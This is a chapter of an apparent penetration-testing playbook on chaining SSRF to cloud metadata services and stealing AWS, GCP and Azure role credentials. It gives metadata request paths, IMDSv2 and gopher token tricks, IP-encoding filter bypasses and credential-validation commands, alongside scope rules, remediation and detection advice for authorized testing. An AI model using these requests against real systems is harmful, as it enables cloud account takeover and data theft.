# Chain 01 — SSRF → Cloud Metadata → Credentials → Cloud Access

> **Chain class:** Server-request primitive → instance identity → cloud API access · **Typical severity:** High → Critical · **Related:** [vulns/06-ssrf.md](../vulns/06-ssrf.md) · [vulns/21-information-disclosure-secrets-misconfig.md](../vulns/21-information-disclosure-secrets-misconfig.md) · [checklists/cloud.md](../checklists/cloud.md)

---

## TL;DR

A server-side request forgery (SSRF) bug lets the attacker make the **application server** send requests. In cloud environments, the server often has access to a **link-local metadata service** that hands out temporary cloud credentials for the attached role/service account. Chain:

```text
SSRF (any URL fetch / redirect / parser)
  → reach 169.254.169.254 or metadata.google.internal (or Azure/other)
  → read instance metadata → role name / token
  → obtain temporary credentials (STS / OAuth token / managed identity token)
  → validate identity with read-only cloud API call
  → report blast radius (and only if authorized: minimal read of in-scope resources)
```

The SSRF itself may look "medium" (e.g., fetch a URL); the cloud identity turns it into **cloud account access**. Whether IMDS is reachable depends on network egress, SSRF URL parser bypasses, and cloud metadata protections (IMDSv2, GCP metadata headers, Azure `Metadata: true`, workload identity restrictions).

> **Safety and scope:** Cloud metadata credentials are live secrets with real permissions. Only test metadata reachability as far as needed to prove impact and only on cloud assets explicitly in scope. Do **not** enumerate resources, read customer data, modify IAM, or persist. Many programs treat metadata access as critical and ask you to stop at identity confirmation (`sts get-caller-identity` or equivalent). Coordinate immediately if credentials appear to grant broad access. Redact all tokens/keys in reports.

---

## 1. Preconditions

| Requirement | Why it matters |
|---|---|
| An SSRF-capable sink (URL fetch, webhook, image/PDF renderer, import-by-URL, XML external entity, open redirect followed server-side, etc.) | The entry primitive |
| SSRF can reach link-local/private IPs (or bypasses protections via redirects, DNS rebinding, alternate IP notations, hostname tricks) | Metadata lives on `169.254.169.254` or internal DNS names |
| Server runs in a cloud with an attached role/service account (EC2 instance profile, ECS task role, EKS pod identity/IRSA, GCE service account, Azure managed identity, etc.) | Provides credentials via metadata |
| Metadata service reachable under the cloud's protection mode | IMDSv1 (no token) is trivial; IMDSv2 requires PUT token; GCP requires `Metadata-Flavor: Google`; Azure requires `Metadata: true`; some SSRF sinks allow custom headers, others don't |
| Attack is within authorized scope | Cloud account access has real-world consequences |

If the app is on-prem/self-hosted or serverless without metadata access, the same SSRF may still reach internal services (see "Lateral options" below).

---

## 2. Chain map

```text
[1] SSRF sink (URL parameter / webhook / file fetch / redirect / XXE)
        │
        ▼
[2] Bypass URL filters / reach metadata endpoint
        │  AWS: http://169.254.169.254/latest/meta-data/
        │  GCP: http://metadata.google.internal/computeMetadata/v1/ (needs Metadata-Flavor: Google)
        │  Azure: http://169.254.169.254/metadata/identity/oauth2/token... (needs Metadata: true)
        │  Others: DigitalOcean, Alibaba, Oracle, OpenStack, Kubernetes
        ▼
[3] Read identity: IAM role name, service account, managed identity
        │
        ▼
[4] Obtain credentials (STS temp keys / OAuth access token / IMDS token)
        │
        ▼
[5] Validate read-only (sts get-caller-identity / tokeninfo / az account show)
        │
        ▼
[6] Assess permissions & report (only with explicit scope: minimal read)
```

---

## 3. Step-by-step validation

### Step 1 — Re-confirm the SSRF primitive

Before touching cloud metadata, prove the SSRF cleanly:

- Callback to `$COLLAB` from the server (HTTP/DNS) — confirms the server makes requests you choose.
- Differential response to a known internal/localhost target vs external target (status, length, timing).
- Test schemes and redirects: `http://`, `https://`, `gopher://` (if supported), `file://` (XXE/file read), open redirects on allowed hosts, and DNS rebinding (`$REBIND_DOMAIN`, a domain you control that resolves to an allowed IP first and to loopback/internal later; use an authorized test DNS service).
- Identify **parser constraints**: URL allowlist, blocklist (`169.254.169.254`, `metadata`, `localhost`), IP literal blocking vs DNS resolution, scheme restrictions, header injection capability.
- See [vulns/06-ssrf.md](../vulns/06-ssrf.md) for bypasses (decimal/octal/hex IPs, IPv6, userinfo, redirects, DNS rebinding, gopher, enclosed alphanumerics, etc.). Only use techniques within scope.

### Step 2 — Probe the metadata service

Probe with the smallest, least intrusive requests. Use the cloud provider matching the target (fingerprint first: response headers, IP ranges, serverless/EC2 hints, timing, `Server` headers, errors, JS config; don't guess blindly and touch multiple providers).

#### AWS EC2 (IMDS)

```http
GET http://169.254.169.254/latest/meta-data/ HTTP/1.1
Host: 169.254.169.254
```

Common paths:

```text
/latest/meta-data/iam/security-credentials/                 → role name(s)
/latest/meta-data/iam/security-credentials/<ROLE_NAME>     → AccessKeyId, SecretAccessKey, Token, Expiration
/latest/meta-data/instance-id
/latest/meta-data/hostname
/latest/meta-data/placement/region
/latest/meta-data/identity-credentials/ec2/security-credentials/ec2-instance  (some setups)
/latest/user-data                                          (can contain secrets/bootstrap scripts)
/latest/dynamic/instance-identity/document                 (account ID, region, instanceId)
```

**IMDSv2:** requires a token first:

```http
PUT http://169.254.169.254/latest/api/token HTTP/1.1
X-aws-ec2-metadata-token-ttl-seconds: 21600
```

Then:

```http
GET http://169.254.169.254/latest/meta-data/iam/security-credentials/
X-aws-ec2-metadata-token: <TOKEN>
```

If the SSRF sink only sends GET without custom headers, IMDSv2 may block credential retrieval; check whether the sink supports method/header injection, CRLF, gopher, or whether another metadata API is reachable.

**ECS task metadata:** with IAM roles for tasks, `AWS_CONTAINER_CREDENTIALS_RELATIVE_URI` holds a path such as `/v2/credentials/<uuid>`, which is appended to `http://169.254.170.2`. The per-task UUID is normally only in the container environment, so SSRF alone needs an env read/LFI or another leak to reach credentials. Task metadata endpoint v4 uses `ECS_CONTAINER_METADATA_URI_V4` (e.g., `http://169.254.170.2/v4/<task-id>`).

**EKS / Kubernetes:** service account token at `/var/run/secrets/kubernetes.io/serviceaccount/token` (needs file read: LFI/XXE) and `AWS_CONTAINER_CREDENTIALS_FULL_URI` / web identity; IRSA exchanges token via STS (`AssumeRoleWithWebIdentity`). From SSRF alone, metadata endpoint may be blocked; chain with file read/SSTI/RCE.

#### GCP Compute Engine

Requires header `Metadata-Flavor: Google`:

```http
GET http://metadata.google.internal/computeMetadata/v1/ HTTP/1.1
Metadata-Flavor: Google
```

or `http://169.254.169.254/computeMetadata/v1/` with the same header.

```text
/computeMetadata/v1/instance/service-accounts/                        → default/, other SAs
/computeMetadata/v1/instance/service-accounts/default/email
/computeMetadata/v1/instance/service-accounts/default/scopes
/computeMetadata/v1/instance/service-accounts/default/token           → access_token, expires_in, token_type
/computeMetadata/v1/project/project-id
/computeMetadata/v1/instance/attributes/?recursive=true               (may include startup scripts/secrets)
```

GCP metadata rejects requests without `Metadata-Flavor: Google` with `403`, so an SSRF sink that cannot set headers cannot read it directly. Read the token through a header-capable sink (webhook tester, API client, OpenAPI import, gopher) or pivot through file/env read. GCP also supports OS Login/Workload Identity Federation; the metadata token is usually the main prize.

#### Azure (VMs / App Service / Functions / AKS)

Azure IMDS requires header `Metadata: true`. Token endpoint:

```http
GET http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/ HTTP/1.1
Metadata: true
```

- `resource` can be `https://management.azure.com/`, `https://vault.azure.net`, `https://storage.azure.com/`, `https://graph.microsoft.com/`, etc. Token is a JWT; decode `aud`/`oid`/`appid`.
- Instance metadata: `http://169.254.169.254/metadata/instance?api-version=2021-02-01` with `Metadata: true`.
- App Service/Functions may expose environment variables with credentials/connection strings (needs file read or env leak); managed identity token via `IDENTITY_ENDPOINT`/`IDENTITY_HEADER` (needs env read + header).
- Azure IMDS only allows one `resource` per token; get minimal resource token needed to validate identity.

#### Other providers (less common)

- **DigitalOcean:** `http://169.254.169.254/metadata/v1/` (no required header historically) → `id`, `hostname`, `region`, `interfaces`, `public_keys`, `user-data`; DO doesn't hand out IAM role creds by default.
- **Alibaba Cloud:** `http://100.100.100.200/latest/meta-data/` → instance metadata, RAM role credentials at `/latest/meta-data/ram/security-credentials/<role>`.
- **Oracle Cloud:** `http://169.254.169.254/opc/v2/instance/` with `Authorization: Bearer Oracle` header; `opc/v1/` older.
- **OpenStack:** `http://169.254.169.254/openstack/latest/meta_data.json` / `user_data`.
- **Kubernetes:** service account token file, `KUBERNETES_SERVICE_HOST` env; cloud metadata as above.
- **Docker/host services:** SSRF to `127.0.0.1` ports (Redis, Docker API 2375, admin panels) — different chain (internal services), still valid impact.

### Step 3 — Read identity, minimize output

- For AWS, you don't need to dump all metadata; read `/latest/meta-data/iam/security-credentials/` then the role JSON. Note `AccessKeyId`, `SecretAccessKey`, `Token` in **private notes only**, never in reports. Record Expiration and role name/instance ID as evidence.
- For GCP, record service account email and scopes; token to private env variable.
- For Azure, decode token claims (`oid`, `appid`, `aud`, `upn` if present) for identity; avoid logging full token.

### Step 4 — Validate credentials with read-only calls

Use a clean terminal/environment, not inside reports or repo. Stop after identity/scope confirmation unless the program explicitly allows minimal resource listing.

**AWS:**

```bash
export AWS_ACCESS_KEY_ID="<redacted>"
export AWS_SECRET_ACCESS_KEY="<redacted>"
export AWS_SESSION_TOKEN="<redacted>"
aws sts get-caller-identity
# → Account, Arn (role/instance), UserId — proves valid temporary credentials
# Optional, only if scope allows: aws iam list-attached-role-policies --role-name <role> (read-only permissions check)
```

**GCP:**

```bash
TOKEN="<access_token>"
curl -s -H "Authorization: Bearer $TOKEN" \
  "https://oauth2.googleapis.com/tokeninfo?access_token=$TOKEN" | jq '{scope,email,expires_in}'
# or: curl -s -H "Authorization: Bearer $TOKEN" https://www.googleapis.com/oauth2/v3/userinfo
# or: curl -s -H "Authorization: Bearer $TOKEN" "https://cloudresourcemanager.googleapis.com/v1/projects" | jq '.projects[] | {projectId,name}'
# (projects.list is read-only; only if scope allows; identity check via tokeninfo is minimal)
```

**Azure:**

```bash
TOKEN="<access_token>"
# Decode JWT payload locally (base64url) to see aud/oid/appid — no API call needed
python3 -c "import base64,json,sys; t=sys.argv[1].split('.')[1]; t+='='*(-len(t)%4); print(json.dumps(json.loads(base64.urlsafe_b64decode(t)),indent=2))" "$TOKEN"
# Read-only identity validation:
curl -s -H "Authorization: Bearer $TOKEN" "https://graph.microsoft.com/v1.0/me" | jq '{displayName,userPrincipalName,id}'
# Or for a service principal, call Microsoft Graph/ARM directly with Authorization: Bearer $TOKEN;
# az account show requires a configured CLI login and adds nothing here
```

**Scope check (optional, read-only, only if permitted):** list attached policies/roles to describe blast radius without touching data:
- AWS: `aws iam list-attached-role-policies`, `aws iam list-role-policies`, `aws sts get-caller-identity`; don't list S3 objects or read secrets unless program explicitly allows and it's needed for impact.
- GCP: `gcloud projects get-iam-policy <project>` (read-only) if allowed; `gcloud auth print-access-token` only re-prints the token you already have.
- Azure: `az role assignment list --assignee <objectId>` (read-only) if allowed.

**Report stop point:** Many programs only need the role ARN/account ID and a note that credentials were valid; don't access customer data, create users, or modify anything.

### Step 5 — Present blast radius

- Role/service account ARN/email, account/project/subscription ID, attached policies/scopes observed read-only.
- What access that likely grants (based on policy names, not by exercising it): e.g., `S3FullAccess`, `AdministratorAccess`, `roles/editor`, `Contributor`.
- Timestamp/expiration of credentials (temporary creds expire; note the window).
- SSRF request/response evidence, minimal and redacted.

---

## 4. Evidence and report template

Include:

1. **Entry primitive:** exact request to the SSRF sink, parameters, bypass technique, raw response or timing/callback proof.
2. **Metadata access:** request path and response snippet showing identity/role (redact credential values, but show field names and role name; or show hash/prefix for access key ID if appropriate — access key ID alone is an identifier, still treat carefully).
3. **Credential validation:** command and output of read-only identity call (`sts get-caller-identity` etc.), redacted account-specific secrets as needed. Do not paste access keys/tokens.
4. **Scope assessment:** attached policies/roles (read-only results), likely impact, what was **not** done (no data access/modification).
5. **Remediation:** IMDSv2 enforcement, hop limit, block egress to metadata, least-privilege roles, SSRF fix at app level, network policies, AWS IAM role session policies, GCP metadata concealment/workload identity, Azure IMDS restrictions, etc.
6. **Timeline/cleanup:** no credentials stored beyond session; if any temporary resources were touched (none ideally), cleanup log.

**Redaction example:**

```text
GET /latest/meta-data/iam/security-credentials/ → "prod-web-role"
GET /latest/meta-data/iam/security-credentials/prod-web-role →
  {"Code":"Success","AccessKeyId":"ASIA...REDACTED","SecretAccessKey":"[REDACTED]","Token":"[REDACTED]","Expiration":"2026-..."}
Read-only validation: aws sts get-caller-identity →
  {"Account":"123456789012","Arn":"arn:aws:sts::123456789012:assumed-role/prod-web-role/i-0abc...","UserId":"AROA...:i-0abc..."}
Attached policies (read-only): AmazonS3FullAccess, SecretsManagerReadWrite
```

---

## 5. Bypasses and complications

| Obstacle | Options (authorized scope only) |
|---|---|
| SSRF blocks `169.254.169.254` string | Alternate IP representations (decimal `2852039166`, octal, hex, IPv6 `[::ffff:169.254.169.254]`), DNS names resolving to it (`169.254.169.254.nip.io`, or your own domain via DNS rebinding), userinfo/redirects; see [vulns/06-ssrf.md](../vulns/06-ssrf.md) |
| SSRF only follows allowlisted domains | Open redirect on allowlisted host to metadata, DNS rebinding, subdomain takeover of allowlisted host, `@` parsing tricks, redirect chain |
| IMDSv2 enforced | Need a token `PUT`; find an SSRF sink with method/header control (webhook testers, API clients, OpenAPI import, PDF renderers with JS/fetch) or gopher (`gopher://169.254.169.254:80/_PUT...`); otherwise chain with file read/RCE/env leak |
| GCP header required | SSRF sink must allow setting `Metadata-Flavor: Google`; otherwise look for file read of service account JSON/env, or a metadata proxy endpoint that sets the header |
| Azure `Metadata: true` header | Same as GCP: header-capable SSRF, or env leak (`IDENTITY_ENDPOINT`/`IDENTITY_HEADER` + file read) |
| Metadata blocked by firewall/network policy | SSRF to other internal services (K8s API, cloud control plane via VPC, admin panels, Redis, DB); file read for env/K8s tokens; check `AWS_CONTAINER_CREDENTIALS_FULL_URI`, etc. |
| SSRF response blind | Use OAST and response-reflecting sinks: metadata responses generally cannot be exfiltrated through a blind SSRF because metadata does not redirect to attacker URLs. Blind SSRF can still prove metadata reachability via timing/status if the sink exposes a differential, or chain with an error-based/exfil primitive. Look for response-reflecting sinks or error messages; otherwise report blind SSRF separately |
| Serverless / no instance role | Check Lambda env vars (file read), ECS task role (metadata URI), App Service env vars, Firebase/GCP functions service account via metadata (when header-capable); role may be minimal |
| Credentials expire quickly | Validate immediately; report exposure even if expired (short window) with expiration evidence |

---

## 6. From identity to impact (only with explicit scope)

The chain is already **critical** at "valid cloud credentials for an attached role" in most programs. Further steps depend on scope and program rules:

1. **Read-only permission enumeration:** AWS `iam list-attached-role-policies` and `iam simulate-principal-policy` for specific actions (read-only); GCP `projects.getIamPolicy`; Azure `roleAssignments/read`. Use to describe blast radius without touching data.
2. **Minimal data proof (if explicitly authorized):** e.g., list one bucket / describe one in-scope resource / `aws sts get-caller-identity` is often enough. Avoid downloading customer data, secrets, or PII.
3. **Lateral movement (explicit RCE/cloud scope):** EC2 SSM, ECS exec, Lambda update, IAM privilege escalation, S3 artifacts, secrets manager → more access. Do not perform unless rules of engagement explicitly allow and coordinate with owner.
4. **Persistence/backdoor:** never. Not authorized by this repository.

**What to report if you stop at validation:** SSRF → metadata → valid role credentials, identity ARN, attached policies (read-only), potential impact (data access/compute control based on policies), and evidence. That is usually a critical finding without touching customer data.

---

## 7. Remediation

### SSRF root cause

- **Allowlist destinations** by scheme/host/port; resolve DNS and validate IP at connect time; block private/link-local/metadata ranges (and IPv6 equivalents) **after** resolution; re-validate on redirects; disable redirect following or restrict to allowlisted hosts.
- Do not allow user-controlled method/headers; strip/ignore `Host`, `X-Forwarded-*` to metadata; use a dedicated egress proxy for outbound fetch features with allowlisted destinations.
- For parsers/renderers (PDF, image, XML/XXE, templates), disable external resource loading or proxy through allowlist; see [06](../vulns/06-ssrf.md), [07](../vulns/07-xxe.md), [10](../vulns/10-ssti.md).
- Never expose raw SSRF responses if not required; even blind SSRF can be chained.

### Cloud identity hardening

- **AWS:** enforce **IMDSv2** (`HttpTokens=required`, `HttpPutResponseHopLimit=1` for containers, or 2 where needed) across instances; disable IMDSv1; use IAM roles with least privilege; restrict outbound access to `169.254.169.254` from app workloads where possible (e.g., IMDSv2 hop limit, network policies); consider EKS Pod Identity/IRSA with scoped roles; monitor CloudTrail for unusual `GetCallerIdentity`/API use from instance roles; use SCPs/permissions boundaries.
- **GCP:** use least-privilege service accounts; avoid default compute service account with broad scopes; set `metadata concealment` / restrict metadata access via network policy/firewall; Workload Identity Federation for GKE; organization policies; monitor audit logs.
- **Azure:** least-privilege managed identities; restrict IMDS via network/NSG where feasible; use federated credentials/workload identity; monitor Entra ID sign-ins/service principal usage.
- **Network egress controls:** block link-local metadata access from workloads that don't need it (host firewall, egress proxy, network policies), but note some cloud providers route metadata at host level outside VPC firewalls — rely on provider controls (IMDSv2 etc.).
- **App-level secret hygiene:** don't put secrets in user-data/startup scripts or env vars where file read/LFI could reach them; use secret managers.

### Detection

- CloudTrail/GuardDuty (AWS), Cloud Audit Logs/Security Command Center (GCP), Entra ID/Azure Defender (Azure) alerts for credential use from unusual locations/services, `GetCallerIdentity` from web servers, metadata endpoint access from unexpected processes, SSRF-like outbound requests.
- Application logs for user-controlled URLs hitting private IPs/metadata hostnames; WAF rules for metadata paths/IPs are a speed bump, not a fix.

---

## 8. Checklist

- [ ] Confirmed SSRF primitive and control over target host/scheme (callback + differential)
- [ ] Identified cloud provider and metadata endpoint (only target's provider)
- [ ] Probed metadata with minimal requests; respected IMDSv2/GCP/Azure header requirements
- [ ] Retrieved role/service account identity and credentials (kept secret, not logged in reports)
- [ ] Validated credential with read-only identity API (`sts get-caller-identity` / `tokeninfo` / JWT decode) immediately
- [ ] Enumerated permissions read-only only if needed and allowed; did not access customer data or modify resources
- [ ] Captured redacted evidence: SSRF request, metadata role response (fields redacted), identity validation output, policy names
- [ ] Reported blast radius and stop point; coordinated with owner if broad access
- [ ] Did not store credentials, create persistence, or touch out-of-scope resources
- [ ] Recommended IMDSv2/least privilege/egress restrictions and SSRF fix

---

## 9. References

- [vulns/06-ssrf.md](../vulns/06-ssrf.md) — SSRF detection, bypasses, cloud metadata section
- [vulns/21-information-disclosure-secrets-misconfig.md](../vulns/21-information-disclosure-secrets-misconfig.md) — secret handling/validation
- [checklists/cloud.md](../checklists/cloud.md) — cloud attack-surface checklist
- AWS: IMDS documentation (IMDSv1/v2, hop limits), IAM best practices, GuardDuty IMDS finding types, `sts get-caller-identity`
- GCP: metadata server docs (`Metadata-Flavor: Google`), Workload Identity Federation, service account best practices
- Azure: Instance Metadata Service docs (`Metadata: true`), Managed Identity, workload identity federation
- Cloud security research: Capital One 2019 SSRF-to-S3 incident (public postmortem), "SSRF to cloud metadata" talks/blog posts (e.g., Rhino Security Labs, Hacking The Cloud), PortSwigger SSRF labs.

**Next chain:** [02 XSS → account takeover](02-xss-to-account-takeover.md) · [00 Chain engineering](00-chain-engineering.md) · [Checklist: cloud](../checklists/cloud.md)
